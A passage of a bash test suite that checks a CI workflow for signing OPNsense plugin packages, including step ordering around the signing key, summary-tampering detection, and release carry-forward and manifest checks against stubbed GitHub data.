	"$(yget "$B" "jobs.review.steps.$(ystep "$rv" review-sums.sh).id") $(yget "$B" "jobs.review.steps.$(ystep "$rv" review-sums.sh).run")" \
	'sums bash scripts/review-sums.sh print "$PACKAGE" out review >> "$GITHUB_OUTPUT"'
expect_eq "review: the artifact is review/" \
	"$(yget "$B" "jobs.review.steps.$(ystep "$rv" actions/upload-artifact).with.name") $(yget "$B" "jobs.review.steps.$(ystep "$rv" actions/upload-artifact).with.path")" \
	"review review/"

# the sign job: everything that can run code as root or fetch anything comes before the key; the
# key is removed whatever happens
sm=$(ymarks "$B" sign)
# both jobs export the plugin source before any artifact reaches the workspace
for j in review sign; do
	expect_eq "$j: the plugin source is exported before every artifact download" \
		"$(ymarks "$B" "$j" | awk '/^plugin-source\.sh$/ && !p { p = NR } /actions\/download-artifact/ && !d { d = NR }
			END { print (p && d && p < d) ? "before" : "after" }')" before
done
expect_eq "sign: the steps in order" "$(tr '\n' ',' <<<"$sm")" \
	"actions/checkout,plugin-source.sh,actions/download-artifact,actions/download-artifact,out-dir.sh review-sums.sh,ubuntu-apt.sh,payload.sh,release.sh,framework-current.sh,pkg-tool.sh,carry-forward.sh,stage,sign-catalogue.sh,unstage,actions/upload-pages-artifact,"
pt_step=$(ystep "$sm" pkg-tool.sh) stage_step=$(ystep "$sm" stage) rel_step=$(ystep "$sm" release.sh)
chk_step=$(ystep "$sm" review-sums.sh)
expect_eq "sign: right after the downloads, the files are checked against review's sums" \
	"$chk_step $(yget "$B" "jobs.sign.steps.$chk_step.run" | tail -2 | tr '\n' ';')" \
	'5 bash scripts/out-dir.sh "$PACKAGE" out;bash scripts/review-sums.sh check "$PACKAGE" out review;'
expect_eq "sign: the sums come from the review job's outputs through env, the commit from the input" \
	"$(for o in PKG MANIFEST SOURCE BUILD; do printf '%s ' "$(yget "$B" "jobs.sign.steps.$chk_step.env.${o}_SHA256")"; done)$(yget "$B" jobs.sign.env.COMMIT)" \
	'${{ needs.review.outputs.pkg_sha256 }} ${{ needs.review.outputs.manifest_sha256 }} ${{ needs.review.outputs.source_sha256 }} ${{ needs.review.outputs.build_sha256 }} ${{ inputs.commit }}'
expect_eq "sign: pkg-tool.sh runs before the key is staged" \
	"$([[ -n $pt_step && -n $stage_step ]] && ((pt_step < stage_step)) && echo before)" before
expect_eq "sign: the version is checked again before the key is staged" \
	"$([[ -n $rel_step && -n $stage_step ]] && ((rel_step < stage_step)) && echo before) $(yget "$B" "jobs.sign.steps.$rel_step.run")" \
	'before bash scripts/release.sh check out/*.pkg'
fw_step=$(ystep "$sm" framework-current.sh)
expect_eq "sign: the framework is checked again before the key is staged" \
	"$([[ -n $fw_step && -n $stage_step ]] && ((fw_step < stage_step)) && echo before) $(yget "$B" "jobs.sign.steps.$fw_step.run")" \
	'before bash scripts/framework-current.sh'
expect_eq "sign: the payload check gets the tree from the source step" \
	"$(yget "$B" "jobs.sign.steps.$(ystep "$sm" payload.sh).env.PLUGIN_TREE") $(yget "$B" "jobs.sign.steps.$(ystep "$sm" payload.sh).run" | grep -c 'payload.sh "$PACKAGE" out "$PLUGIN_DIR" "$PLUGIN_TREE"')" \
	'${{ steps.source.outputs.tree }} 1'
expect_eq "sign: downloads package into out and review into review" \
	"$(for i in 3 4; do printf '%s=%s ' "$(yget "$B" "jobs.sign.steps.$i.with.name")" "$(yget "$B" "jobs.sign.steps.$i.with.path")"; done)" \
	"package=out review=review "
expect_eq "sign: the key comes from the release environment's secret" \
	"$(yget "$B" "jobs.sign.steps.$stage_step.env.PKG_SIGNING_KEY")" '${{ secrets.PKG_SIGNING_KEY }}'
expect_eq "sign: the key is staged private, and an empty secret fails" \
	"$(yget "$B" "jobs.sign.steps.$stage_step.run" | awk '/^umask 077$/ { u = 1 } /-z "\$PKG_SIGNING_KEY"/ { e = 1 } END { print u + e }')" 2
expect_eq "sign: the key is removed whatever happened" "$(yget "$B" "jobs.sign.steps.$(ystep "$sm" unstage).if")" "always()"
expect_eq "sign: a missing artifact is named" \
	"$(yget "$B" "jobs.sign.steps.$(ystep "$sm" out-dir.sh).run" | awk '/no package artifact: re-run the whole workflow/ { n++ } END { print n + 0 }')" 1
for s in payload.sh sign-catalogue.sh; do
	expect_eq "sign: $s output is never read as a workflow command" \
		"$(yget "$B" "jobs.sign.steps.$(ystep "$sm" "$s").run" | awk '/::stop-commands::/ { print "stopped" }')" stopped
done
expect_eq "sign: the carried releases must be the review job's manifest's" \
	"$(yget "$B" "jobs.sign.steps.$(ystep "$sm" carry-forward.sh).env.MANIFEST")" review/manifest
expect_eq "sign: the Pages site is site/" "$(yget "$B" "jobs.sign.steps.$(ystep "$sm" actions/upload-pages-artifact).with.path")" site
# a re-run of sign after the artifacts expired: both downloads go on when theirs is gone, and the check
# step refuses anything but their success first, with its own message
for id in package review; do
	n=$(awk -F'\t' -v id="$id" '$1 ~ /^jobs\.sign\.steps\.[0-9]+\.id$/ && $2 == id { split($1, a, "."); print a[4] }' <<<"$B")
	expect_eq "sign: the $id download goes on when the artifact is gone" \
		"$(yget "$B" "jobs.sign.steps.$n.continue-on-error") $(yget "$B" "jobs.sign.steps.$n.uses" | sed 's/@.*//') $(yget "$B" "jobs.sign.steps.$n.with.name")" \
		"true actions/download-artifact $id"
done
expect_eq "sign: the check reads both downloads' outcomes" \
	"$(yget "$B" "jobs.sign.steps.$chk_step.env.PACKAGE_ARTIFACT") $(yget "$B" "jobs.sign.steps.$chk_step.env.REVIEW_ARTIFACT")" \
	'${{ steps.package.outcome }} ${{ steps.review.outcome }}'
expect_eq "sign: and refuses anything but success before it reads the files" \
	"$(yget "$B" "jobs.sign.steps.$chk_step.run" | head -4 | tr '\n' ';')" \
	'if [ "$PACKAGE_ARTIFACT" != success ] || [ "$REVIEW_ARTIFACT" != success ]; then;echo "::error::no package artifact: re-run the whole workflow";exit 1;fi;'
# the approver reads the review job's summary only, and the build job writes none: text under the build
# job's summary means its runner was tampered with. Only review's summary step names the summary file,
# and no script the build job runs does.
# writers <flattened>: the paths of the values that name GITHUB_STEP_SUMMARY
writers() { awk -F'\t' 'index($2, "GITHUB_STEP_SUMMARY") { print $1 }' <<<"$1" | tr '\n' ' '; }
expect_eq "build.yml: only the review job's summary step writes the job summary" "$(writers "$B")" \
	"jobs.review.steps.$(ystep "$rv" summary.sh).run "
for s in packages.sh upstream.sh framework-current.sh out-dir.sh build-package.sh; do
	expect_eq "build: $s, which the build job runs, names no job summary" "$(grep -c GITHUB_STEP_SUMMARY "$root/scripts/$s")" 0
done
awk '{ print } /^  build:$/ { b = 1 } b && /^    steps:$/ { print "      - run: echo \"## Approve\" >> \"$GITHUB_STEP_SUMMARY\""; b = 0 }' \
	"$wf/build.yml" >"$T/mutant.yml"
expect_eq "writers: a build job step writing the summary is found" "$(writers "$(yflat "$T/mutant.yml")" | wc -w | tr -d ' ')" 2

# --- release.sh and carry-forward.sh -----------------------------------------
export PATH="$root/tests/stub:$PATH" GH_REPO=Org/repo
unset GITHUB_SHA
sum() { sha256sum "$1" | awk '{print $1}'; }
# Templates/ and Keywords/ of opnsense/plugins at master and at the pin as gh api serves them (the listing of
# each directory, and each file's content): the templates as they are there, and keyword files shaped as there
# (a comment header, here a synthetic one) holding the flags and script bodies pkg create reads
up_templates='[{"name":"actions.d","type":"file"},{"name":"configure","type":"file"},{"name":"models","type":"file"},
 {"name":"rc.loader.d","type":"file"},{"name":"templates","type":"file"},{"name":"version","type":"file"}]'
up_keywords='[{"name":"sample.ucl","type":"file"},{"name":"shadow.ucl","type":"file"}]'
updir="$T/upstream"
mkdir -p "$updir/Templates" "$updir/Keywords"
printf '%s\n' 'if [ -f /usr/local/etc/rc.d/configd ]; then /usr/local/etc/rc.d/configd restart; fi' >"$updir/Templates/actions.d"
printf '%s\n' 'if [ -f /usr/local/etc/rc.configure_plugins ]; then echo "Reloading plugin configuration"; /usr/local/etc/rc.configure_plugins %%ARG%%; fi' \
	>"$updir/Templates/configure"
printf '%s\n' 'if [ -f /usr/local/opnsense/mvc/script/run_migrations.php ]; then /usr/local/opnsense/mvc/script/run_migrations.php %%ARG%%; fi' \
	>"$updir/Templates/models"
printf '%s\n' 'if [ -f /usr/local/etc/rc.configure_firmware ]; then echo "Reloading firmware configuration"; /usr/local/etc/rc.configure_firmware; fi' \
	>"$updir/Templates/rc.loader.d"
printf '%s\n' 'if [ -f /usr/local/sbin/configctl ]; then echo -n "Reloading template %%ARG%%: "; /usr/local/sbin/configctl template reload %%ARG%%; fi' \
	>"$updir/Templates/templates"
cat >"$updir/Templates/version" <<'EOF'
{
    "product_abi": "%%PLUGIN_ABI%%",
    "product_arch": "%%PLUGIN_ARCH%%",
    "product_conflicts": "%%PLUGIN_CONFLICTS%%",
    "product_email": "%%PLUGIN_MAINTAINER%%",
    "product_fingerprint": "%%PLUGIN_HASH%%:%%PLUGIN_TREE%%",
    "product_hash": "%%PLUGIN_HASH%%",
    "product_id": "%%PLUGIN_PKGNAME%%",
    "product_name": "%%PLUGIN_NAME%%",
    "product_tier": "%%PLUGIN_TIER%%",
    "product_tree": "%%PLUGIN_TREE%%",
    "product_version": "%%PLUGIN_PKGVERSION%%",
    "product_website": "%%PLUGIN_WWW%%"
}
EOF
up_head='# MAINTAINER: maintainer@example.org
#
# @%s etc/somefile.conf.sample
# (an illustrative header: master'"'"'s comments are not compared)

actions: [file(1)]
arguments: true
post-install: <<EOD
  case "%%1" in
  /*) sample_file="%%1" ;;
  *) sample_file="%%D/%%1" ;;
  esac
  target_file="${sample_file%%.sample}"
  set -- %%@
  if [ $# -eq 2 ]; then
      target_file=${2}
  fi
  case "${target_file}" in
  /*) target_file="${target_file}" ;;
  *) target_file="%%D/${target_file}" ;;
  esac
  if ! [ -f "${target_file}" ]; then
    /bin/cp -p "${sample_file}" "${target_file}"
  fi
EOD
pre-deinstall: <<EOD
  case "%%1" in
  /*) sample_file="%%1" ;;
  *) sample_file="%%D/%%1" ;;
  esac
  target_file="${sample_file%%.sample}"
  set -- %%@
  if [ $# -eq 2 ]; then
      set -- %%@
      target_file=${2}
  fi
  case "${target_file}" in
  /*) target_file="${target_file}" ;;
  *) target_file="%%D/${target_file}" ;;
  esac
'
# shellcheck disable=SC2059 # the format is the fixture's own text
{
	printf "$up_head" sample
	printf '%s\n' '  if cmp -s "${target_file}" "${sample_file}"; then' '    rm -f "${target_file}"' '  fi' EOD
} >"$updir/Keywords/sample.ucl"
# shellcheck disable=SC2059
{
	printf "$up_head" shadow
	printf '%s\n' '  rm -f "${target_file}"' EOD
} >"$updir/Keywords/shadow.ucl"
upmaster=9999999999999999999999999999999999999999
# fwtrees <commit> <Mk> <Keywords> <Templates> <Scripts>: opnsense/plugins' root tree at <commit>, each of the four
# framework directories a tree whose sha is its argument repeated to 40 hex digits, beside a file and another tree
fwtrees() {
	local c=$1 j
	j=$(jq -cn --arg mk "$2" --arg kw "$3" --arg tp "$4" --arg sc "$5" '
		def h($x): [range(40 / ($x | length))] | map($x) | join("");
		{sha: "0000000000000000000000000000000000000000", truncated: false, tree: [
			{path: "LICENSE", type: "blob", sha: h("f0")},
			{path: "Keywords", type: "tree", sha: h($kw)}, {path: "Mk", type: "tree", sha: h($mk)},
			{path: "Scripts", type: "tree", sha: h($sc)}, {path: "Templates", type: "tree", sha: h($tp)},
			{path: "net", type: "tree", sha: h("e0")}]}')
	printf '%s\n' "$j" >"$STUB/roottrees/opnsense/plugins/$c.json"
}
reset_stub() {
	export STUB="$T/stub"
	rm -rf "$STUB"
	mkdir -p "$STUB/notes" "$STUB/assets"
	# opnsense/plugins at master and at the pin; the pin is an ancestor of master (compare says ahead)
	for ref in master "$pin"; do
		mkdir -p "$STUB/contents/opnsense/plugins/$ref" "$STUB/raw/opnsense/plugins/$ref"
		printf '%s\n' "$up_templates" >"$STUB/contents/opnsense/plugins/$ref/Templates"
		printf '%s\n' "$up_keywords" >"$STUB/contents/opnsense/plugins/$ref/Keywords"
		cp -R "$updir/Templates" "$updir/Keywords" "$STUB/raw/opnsense/plugins/$ref/"
	done
	mkdir -p "$STUB/compare/opnsense/plugins" "$STUB/trees/Org/plugins" "$STUB/commits/Org/plugins"
	printf '{"status":"ahead"}\n' >"$STUB/compare/opnsense/plugins/$pin...master.json"
	# framework-current.sh: master is the commit $upmaster, whose four framework trees are the pin's
	mkdir -p "$STUB/branchcommits/opnsense/plugins" "$STUB/roottrees/opnsense/plugins"
	printf '{"sha":"%s","commit":{"tree":{"sha":"%s"}}}\n' "$upmaster" "$upmaster" >"$STUB/branchcommits/opnsense/plugins/master.json"
	fwtrees "$pin" a1 b1 c1 d1
	fwtrees "$upmaster" a1 b1 c1 d1
	printf '{"status":"ahead"}\n' >"$STUB/compare/opnsense/plugins/$pin...$upmaster.json"
	: >"$STUB/tags"
	echo '[]' >"$STUB/releases.json"
	echo '[]' >"$STUB/issues.json"
	: >"$STUB/issue_calls"
}
# publish <tag> <published-at> [notes-sha] [created-at]: a release holding <tag>.pkg. As on GitHub,
# createdAt is the date of the tagged commit (so two releases of one commit share it), publishedAt is
# when the release was made, and gh lists the newest first.
publish() {
	local tag=$1 at=$2 created=${4:-$2} f
	mkdir -p "$STUB/assets/$tag"
	f="$STUB/assets/$tag/$tag.pkg"
	echo "bytes of $tag" >"$f"
	printf 'Built from Org/plugins, net/alpha, commit 0000000, in opnsense/plugins fedcba9.\n\nsha256: %s\n' "${3:-$(sum "$f")}" >"$STUB/notes/$tag"
	echo "$tag" >>"$STUB/tags"
	jq --arg t "$tag" --arg p "$at" --arg c "$created" '[{tagName: $t, createdAt: $c, publishedAt: $p}] + .' "$STUB/releases.json" >"$STUB/r"
	mv "$STUB/r" "$STUB/releases.json"
}
rel() { bash "$root/scripts/release.sh" "$@"; }
# live [-s <series>] <name-version>...: the packages.txt the live site serves for a series (default 26.7)
live() {
	local s=26.7 nv d
	if [[ $1 == -s ]]; then s=$2 && shift 2; fi
	d="$T/livesite/FreeBSD:15:amd64/$s/latest"
	mkdir -p "$d"
	for nv in "$@"; do printf 'Name           : %s\nVersion        : %s\nOrigin         : opnsense/%s\n\n' "${nv%-*}" "${nv##*-}" "${nv%-*}"; done >"$d/packages.txt"
}
export LIVE_SITE=https://live.test STUB_LIVE_URL=https://live.test STUB_LIVE="$T/livesite"
names() { (cd "$1" && printf '%s ' *); }
# cf <built>: carry-forward in $T/cfw with $T/packages.conf and $T/repo.conf; trees land under $T/cfw/site
cf() { (rm -rf "$T/cfw" && mkdir -p "$T/cfw" && cd "$T/cfw" && bash "$S/carry-forward.sh" "$@"); }
tree() { echo "$T/cfw/site/FreeBSD:15:amd64/${1:-26.7}/latest/All"; }
# cfok <built>: carry-forward that must succeed
cfok() { cf "$@" >/dev/null || bad "carry-forward $* exited non-zero"; }

reset_stub
mkdir -p "$T/out"
echo new >"$T/out/os-alpha-1.1.pkg"
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-1.1_1 2026-01-02T00:00:00Z
expect_eq "check new (a longer tag with the same prefix exists)" "$(rel check "$T/out/os-alpha-1.1.pkg")" "os-alpha-1.1"
echo x >"$T/out/os-alpha-1.0.pkg"
expect_fail "check existing" rel check "$T/out/os-alpha-1.0.pkg"
expect_fail "check two files" rel check "$T/out/os-alpha-1.0.pkg" "$T/out/os-alpha-1.1.pkg"
expect_fail "check no file" rel check "$T/out/missing.pkg"
expect_fail "check not a .pkg" rel check "$T/packages.conf"
touch "$STUB/fail_api"
expect_fail "check with the api down" rel check "$T/out/os-alpha-1.1.pkg"
rm "$STUB/fail_api"
GITHUB_SHA=abc123 rel create "$T/out/os-alpha-1.1.pkg" "Built from Org/plugins, net/alpha, commit 1234567, in opnsense/plugins fedcba9." >/dev/null
expect_eq "create header" "$(head -1 "$STUB/created")" "os-alpha-1.1|os-alpha-1.1.pkg|abc123"
expect_eq "create source line" "$(sed -n 2p "$STUB/created")" "Built from Org/plugins, net/alpha, commit 1234567, in opnsense/plugins fedcba9."
expect_eq "create sha line" "$(grep '^sha256: ' "$STUB/created")" "sha256: $(sum "$T/out/os-alpha-1.1.pkg")"
printf 'series: 26.7\nphp: 85\n' >"$T/out/build"
echo two >"$T/out/os-alpha-1.2.pkg"
rel create "$T/out/os-alpha-1.2.pkg" "Built from here." "$T/out/build" >/dev/null
expect_eq "create with the build environment" "$(sed -n '/^os-alpha-1.2|/,$p' "$STUB/created" | sed -n '2,5p')" \
	$'Built from here.\n\nseries: 26.7\nphp: 85'
expect_fail "create with a missing build file" rel create "$T/out/os-alpha-1.2.pkg" "src" "$T/out/none"
expect_fail "create existing" rel create "$T/out/os-alpha-1.0.pkg" "src"
expect_fail "create empty source" rel create "$T/out/os-alpha-1.1.pkg" ""
expect_fail "create two-line source" rel create "$T/out/os-alpha-1.1.pkg" $'a\nb'

rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
conf 'os-alpha        Org/plugins br   net/alpha yes' \
	'os-alpha-extra  Org/plugins br   net/extra yes' \
	'os-beta         Org/plugins br   net/beta  no' \
	'os-vendor       .           main vendor/v  yes'
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-1.1 2026-01-03T00:00:00Z
publish os-alpha-extra-2.0 2026-01-04T00:00:00Z
publish os-beta-9.0 2026-01-05T00:00:00Z
publish os-vendor-1.0_1 2026-01-02T00:00:00Z
live os-alpha-1.1 os-alpha-extra-2.0 os-vendor-1.0_1
cfok os-vendor
expect_eq "carries the newest of each other catalogue package, never a release-only one" \
	"$(names "$(tree)")" "os-alpha-1.1.pkg os-alpha-extra-2.0.pkg "
expect_eq "carries the bytes" "$(cat "$(tree)/os-alpha-1.1.pkg")" "bytes of os-alpha-1.1"
cfok os-alpha
expect_eq "a name prefix does not capture another package's releases" \
	"$(names "$(tree)")" "os-alpha-extra-2.0.pkg os-vendor-1.0_1.pkg "
expect_fail "built package not in the catalogue" cf os-beta
live os-alpha-1.2 os-alpha-extra-2.0 os-vendor-1.0_1
expect_fail "live serves a build that has no release (a publish whose release job failed)" cf os-vendor
expect_fail "the same, for the package being built" cf os-alpha
# the live site may be the previous deploy, cached, or a deploy whose release job failed: the message names both
err=$(cf os-vendor 2>&1 >/dev/null)
expect_eq "a live catalogue that disagrees with the releases: the message names the cache and the failed release" \
	"$(grep -c 'Pages caches each file for up to 10 minutes' <<<"$err") $(grep -c 'otherwise the publish that deployed it has no release yet: re-run its failed jobs; do not publish again' <<<"$err")" "1 1"
live os-alpha-1.1 os-vendor-1.0_1
expect_fail "live lacks a catalogue package that has a release" cf os-vendor
rm -r "$T/livesite"
expect_fail "live catalogue unreadable" cf os-vendor
mkdir -p "$T/livesite/FreeBSD:15:amd64/26.7/latest"
echo 503 >"$T/livesite/FreeBSD:15:amd64/26.7/latest/packages.txt.status"
expect_eq "a live site that answers 503 is unreadable, not empty" \
	"$(cf os-vendor 2>&1 >/dev/null | grep -c 'cannot read')" "1"
rm "$T/livesite/FreeBSD:15:amd64/26.7/latest/packages.txt.status"
publish os-vendor-1.0_2 2026-01-06T00:00:00Z "$(printf '0%.0s' {1..64})"
live os-alpha-1.1 os-alpha-extra-2.0 os-vendor-1.0_2
expect_fail "sha256 mismatch" cf os-alpha
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
live os-alpha-1.0
expect_fail "missing release" cf os-alpha
reset_stub
publish os-alpha-extra-2.0 2026-01-02T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
live os-alpha-extra-2.0 os-vendor-1.0
cfok os-alpha
expect_eq "a new package, not yet live or released, can be published" "$(names "$(tree)")" "os-alpha-extra-2.0.pkg os-vendor-1.0.pkg "
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-extra-2.0 2026-01-02T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
live os-alpha-1.0 os-alpha-extra-2.0 os-vendor-1.0
cfok os-alpha
expect_eq "consistent live catalogue and releases carry forward" "$(names "$(tree)")" "os-alpha-extra-2.0.pkg os-vendor-1.0.pkg "
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z "" 2026-01-01T00:00:00Z
publish os-alpha-1.1 2026-01-02T00:00:00Z "" 2026-01-01T00:00:00Z
publish os-alpha-extra-2.0 2026-01-02T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
live os-alpha-1.1 os-alpha-extra-2.0 os-vendor-1.0
cfok os-vendor
expect_eq "two releases tagged on one commit: the later published is the newest" "$(names "$(tree)")" "os-alpha-1.1.pkg os-alpha-extra-2.0.pkg "
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-extra-2.0 2026-01-02T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
live os-alpha-1.0 os-alpha-extra-2.0 os-vendor-1.0
printf 'no checksum here\n' >"$STUB/notes/os-vendor-1.0"
expect_fail "notes without sha256" cf os-alpha
printf 'sha256: %s\nsha256: %s\n' "$(sum "$STUB/assets/os-vendor-1.0/os-vendor-1.0.pkg")" "$(sum "$STUB/assets/os-vendor-1.0/os-vendor-1.0.pkg")" >"$STUB/notes/os-vendor-1.0"
expect_fail "notes with two sha256 lines" cf os-alpha

# two served series: 27.1 is the target, 26.7 stays frozen at its last releases
rc 'ABI=FreeBSD:15:amd64' 'SERIES=27.1' 'SERVE=FreeBSD:15:amd64/26.7 FreeBSD:15:amd64/27.1'
reset_stub
rm -rf "$T/livesite"
publish os-alpha-1.1 2026-01-03T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
publish os-alpha-1.1_1 2026-02-01T00:00:00Z
printf 'Built.\n\nseries: 27.1\n\nsha256: %s\n' "$(sum "$STUB/assets/os-alpha-1.1_1/os-alpha-1.1_1.pkg")" >"$STUB/notes/os-alpha-1.1_1"
live -s 26.7 os-alpha-1.1 os-vendor-1.0
live -s 27.1 os-alpha-1.1_1
cfok os-vendor
expect_eq "series: the target tree carries the 27.1 builds" "$(names "$(tree 27.1)")" "os-alpha-1.1_1.pkg "
expect_eq "series: the frozen tree carries its own releases, the built package's included" "$(names "$(tree 26.7)")" "os-alpha-1.1.pkg os-vendor-1.0.pkg "
live -s 26.7 os-alpha-1.0 os-vendor-1.0
expect_fail "series: a frozen tree serving other than its newest releases" cf os-vendor
live -s 26.7 os-alpha-1.1 os-vendor-1.0
rm -rf "$T/livesite/FreeBSD:15:amd64/27.1"
reset_stub
publish os-alpha-1.1 2026-01-03T00:00:00Z
publish os-alpha-extra-2.0 2026-01-04T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
live -s 26.7 os-alpha-1.1 os-alpha-extra-2.0 os-vendor-1.0
cfok os-vendor
expect_eq "series: the first publish into a new series succeeds with nothing else released for it" \
	"$(names "$(tree 27.1)" 2>/dev/null)" "* "
expect_eq "series: the first publish keeps the old series whole" "$(names "$(tree 26.7)")" \
	"os-alpha-1.1.pkg os-alpha-extra-2.0.pkg os-vendor-1.0.pkg "
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
# the served trees, read again to make them, cannot be read: the run fails (set -e holds), even with
# nothing to carry; a stand-in repo.sh fails its second "serve" (carry-plan.sh asks first)
rm -rf "$T/cfs" && cp -R "$S" "$T/cfs" && mv "$T/cfs/repo.sh" "$T/cfs/repo.real.sh"
cat >"$T/cfs/repo.sh" <<'EOF'
#!/bin/sh
if [ "$1" = serve ]; then
	n=$(($(cat "$CFS_COUNT" 2>/dev/null || echo 0) + 1))
	echo "$n" >"$CFS_COUNT"
	[ "$n" -lt 2 ] || { echo "repo.sh: cannot read repo.conf" >&2; exit 1; }
fi
exec sh "$(dirname "$0")/repo.real.sh" "$@"
EOF
conf 'os-alpha Org/plugins br net/alpha yes'
reset_stub
rm -rf "$T/livesite"
rm -f "$T/cfs.count"
expect_fail "carry-forward: served trees it cannot read fail the run" \
	sh -c 'rm -rf "$1/cfw" && mkdir -p "$1/cfw" && cd "$1/cfw" && CFS_COUNT="$1/cfs.count" bash "$1/cfs/carry-forward.sh" os-alpha' \
	_ "$T"
expect_eq "carry-forward: carry-plan.sh read the trees first" "$(cat "$T/cfs.count" 2>/dev/null)" 2
conf 'os-alpha        Org/plugins br   net/alpha yes' \
	'os-alpha-extra  Org/plugins br   net/extra yes' \
	'os-beta         Org/plugins br   net/beta  no' \
	'os-vendor       .           main vendor/v  yes'

# --- manifest.sh and carry-forward's manifest ---------------------------------------
# mf <built>: manifest.sh in $T/mo with the cf configuration
C40=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
mf() {
	rm -rf "$T/mo" && mkdir -p "$T/mo"
	echo built >"$T/mo/$1-1.1.pkg"
	COMMIT=$C40 bash "$S/manifest.sh" "$1" "$T/mo"
}
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-extra-2.0 2026-01-04T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
mkdir -p "$STUB/immutable"
touch "$STUB/immutable/os-vendor-1.0"
rm -rf "$T/livesite"
live os-alpha-1.0 os-alpha-extra-2.0 os-vendor-1.0
mf os-alpha || bad "manifest.sh exited non-zero"
M="$T/mo/manifest"
alpha_extra_sum=$(sum "$STUB/assets/os-alpha-extra-2.0/os-alpha-extra-2.0.pkg")
vendor_sum=$(sum "$STUB/assets/os-vendor-1.0/os-vendor-1.0.pkg")
expect_eq "manifest: sorted lines, the carried releases with their immutability, the built package, the commit" \
	"$(cat "$M")" "built os-alpha-1.1.pkg $(sum "$T/mo/os-alpha-1.1.pkg")
carry FreeBSD:15:amd64/26.7 os-alpha-extra-2.0 $alpha_extra_sum immutable=no
carry FreeBSD:15:amd64/26.7 os-vendor-1.0 $vendor_sum immutable=yes
commit $C40"
expect_eq "manifest: sorted" "$(LC_ALL=C sort "$M")" "$(cat "$M")"
expect_eq "manifest: ends with a newline" "$(tail -c1 "$M" | od -An -c | tr -d ' ')" '\n'
cfok os-alpha
expect_eq "carry-forward writes the carry lines manifest.sh lists, in the working directory" \
	"$(cat "$T/cfw/manifest.carry")" "$(grep '^carry ' "$M")"
expect_eq "nothing but the trees appears under site/" "$(cd "$T/cfw" && find site -type f | grep -vc '/All/os-')" "0"
expect_eq "no manifest file under site/" "$(cd "$T/cfw" && find site -iname '*manifest*' | wc -l | tr -d ' ')" "0"
mfcf() { MANIFEST="$1" cf os-alpha; }
mfcfok() { mfcf "$1" >/dev/null 2>&1 || bad "carry-forward against $1 exited non-zero"; }
mfcfok "$M"
cp "$M" "$T/m.shuffled"
LC_ALL=C sort -r "$M" >"$T/m.shuffled"
mfcfok "$T/m.shuffled"
printf '%s' "$(cat "$M")" >"$T/m.nonl"
mfcfok "$T/m.nonl"
printf '%s' "$(grep '^carry ' "$M" | LC_ALL=C sort -r)" >"$T/m.carryonly"
mfcfok "$T/m.carryonly"
expect_eq "an empty approved carry list is not equal" "$(printf 'commit %s\n' "$C40" >"$T/m.none"; mfcf "$T/m.none" 2>&1 >/dev/null | grep -c 'differ from the approved manifest')" "1"
sed "s/$vendor_sum/$(printf '0%.0s' {1..64})/" "$M" >"$T/m.sha"
expect_fail "a changed sha256 fails" mfcf "$T/m.sha"
expect_eq "a changed sha256 is reported as a difference" "$(mfcf "$T/m.sha" 2>&1 >/dev/null | grep -c 'differ from the approved manifest')" "1"
sed 's/os-vendor-1.0 /os-vendor-0.9 /' "$M" >"$T/m.tag"
expect_fail "a changed tag fails" mfcf "$T/m.tag"
sed 's/immutable=yes/immutable=no/' "$M" >"$T/m.imm"
expect_fail "a changed immutability fails" mfcf "$T/m.imm"
grep -v 'os-vendor' "$M" >"$T/m.drop"
expect_fail "a missing carry line fails" mfcf "$T/m.drop"
expect_fail "an unreadable manifest fails" mfcf "$T/none"
# a release changing between approval and signing: a newer one is published
publish os-alpha-extra-2.1 2026-01-09T00:00:00Z
live os-alpha-1.0 os-alpha-extra-2.1 os-vendor-1.0
expect_fail "a newer release after the manifest was made fails" mfcf "$M"
reset_stub
publish os-alpha-1.0 2026-01-01T00:00:00Z
publish os-alpha-extra-2.0 2026-01-04T00:00:00Z
publish os-vendor-1.0 2026-01-02T00:00:00Z
live os-alpha-1.0 os-alpha-extra-2.0 os-vendor-1.0
mkdir -p "$STUB/immutable"
# the live site unreachable: the existing message, not a mismatch
echo 503 >"$T/livesite/FreeBSD:15:amd64/26.7/latest/packages.txt.status"
out=$(MANIFEST="$M" cf os-alpha 2>&1 >/dev/null)
expect_eq "Pages unreachable still reports the live site" "$(grep -c 'cannot read .* (HTTP 503)' <<<"$out")" "1"
expect_eq "Pages unreachable is not a manifest mismatch" "$(grep -c 'differ' <<<"$out")" "0"
expect_fail "manifest.sh with Pages unreachable" mf os-alpha
rm "$T/livesite/FreeBSD:15:amd64/26.7/latest/packages.txt.status"
# REQUIRE_IMMUTABLE_RELEASES
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' 'REQUIRE_IMMUTABLE_RELEASES=yes'
expect_fail "required immutable, newest release is not" cf os-alpha
expect_eq "the die message names the release" "$(cf os-alpha 2>&1 >/dev/null | grep -c 'not immutable: os-alpha-extra-2.0 os-vendor-1.0')" "1"
touch "$STUB/immutable/os-alpha-extra-2.0"
expect_fail "required immutable, one of two is not" cf os-alpha
touch "$STUB/immutable/os-vendor-1.0"
cfok os-alpha
expect_eq "required immutable, all are: carried" "$(names "$(tree)")" "os-alpha-extra-2.0.pkg os-vendor-1.0.pkg "
